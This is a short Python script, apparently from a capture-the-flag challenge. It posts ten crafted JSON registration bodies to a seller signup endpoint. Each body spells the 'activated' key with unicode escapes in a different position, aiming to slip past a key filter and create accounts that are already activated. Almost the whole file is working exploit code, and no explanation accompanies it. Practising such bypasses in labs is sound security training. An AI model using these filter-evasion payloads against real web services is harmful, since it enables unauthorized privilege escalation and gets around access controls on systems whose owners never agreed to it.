import requests

BASE_URL = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"

# Raw JSON strings with different unicode escape positions
escapes = [
    '{"username": "u1", "password": "pass", "bio": "bio", "\\u0061ctivated": true}',
    '{"username": "u2", "password": "pass", "bio": "bio", "a\\u0063tivated": true}',
    '{"username": "u3", "password": "pass", "bio": "bio", "ac\\u0074ivated": true}',
    '{"username": "u4", "password": "pass", "bio": "bio", "act\\u0069vated": true}',
    '{"username": "u5", "password": "pass", "bio": "bio", "acti\\u0076ated": true}',
    '{"username": "u6", "password": "pass", "bio": "bio", "activ\\u0061ted": true}',
    '{"username": "u7", "password": "pass", "bio": "bio", "activa\\u0074ed": true}',
    '{"username": "u8", "password": "pass", "bio": "bio", "activat\\u0065d": true}',
    '{"username": "u9", "password": "pass", "bio": "bio", "activate\\u0064": true}',
    '{"username": "u10", "password": "pass", "bio": "bio", "\\u0061\\u0063\\u0074\\u0069\\u0076\\u0061\\u0074\\u0065\\u0064": true}',
]

headers = {"Content-Type": "application/json"}

print("=== TESTING UNICODE ESCAPES FOR ACTIVATED KEY ===")
for payload in escapes:
    r = requests.post(f"{BASE_URL}/register/seller", data=payload.encode('utf-8'), headers=headers)
    print(f"Payload: {payload[:65]}... -> Status: {r.status_code}, Body: {r.text}")
